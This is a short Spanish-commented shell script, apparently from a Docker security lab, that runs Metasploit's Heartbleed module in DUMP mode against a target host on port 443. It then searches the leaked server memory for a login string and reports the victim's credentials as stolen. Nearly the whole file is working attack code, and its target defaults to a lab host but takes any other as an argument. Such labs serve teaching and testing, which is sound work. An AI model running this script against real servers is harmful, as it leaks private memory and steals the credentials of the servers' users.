#!/bin/sh
# Ataque Heartbleed con metasploit (de manera automatizada),
# como alternativa al exploit en Python. Vuelca memoria del servidor y
# busca las credenciales.
# Se usa el siguiente comando para lanzar el ataque:
#   docker compose exec metasploit /lab/attack-msf.sh
TARGET="${1:-servidor}"
MSF=/usr/src/metasploit-framework/msfconsole
OUT=/tmp/msf-leak.txt

echo "=================================================="
echo "  HEARTBLEED con METASPLOIT  ->  $TARGET:443"
echo "=================================================="
echo "[*] Lanzando auxiliary/scanner/ssl/openssl_heartbleed (action DUMP)"

"$MSF" -q -x "use auxiliary/scanner/ssl/openssl_heartbleed; set RHOSTS $TARGET; set RPORT 443; set action DUMP; set LEAK_COUNT 40; set VERBOSE true; run; exit" > "$OUT" 2>&1

grep -aE "Heartbeat response with leak|VULNERABLE|complete" "$OUT" | head -5
echo
if grep -aoE "username=SSI&password=TestSSI&login_user=" "$OUT" | sort | uniq -c ; then
  echo
  echo "[+] Credenciales de la victima robadas con Heartbleed."
else
  echo "[-] No aparecieron esta vez. Repite el login y vuelve a lanzar."
fi
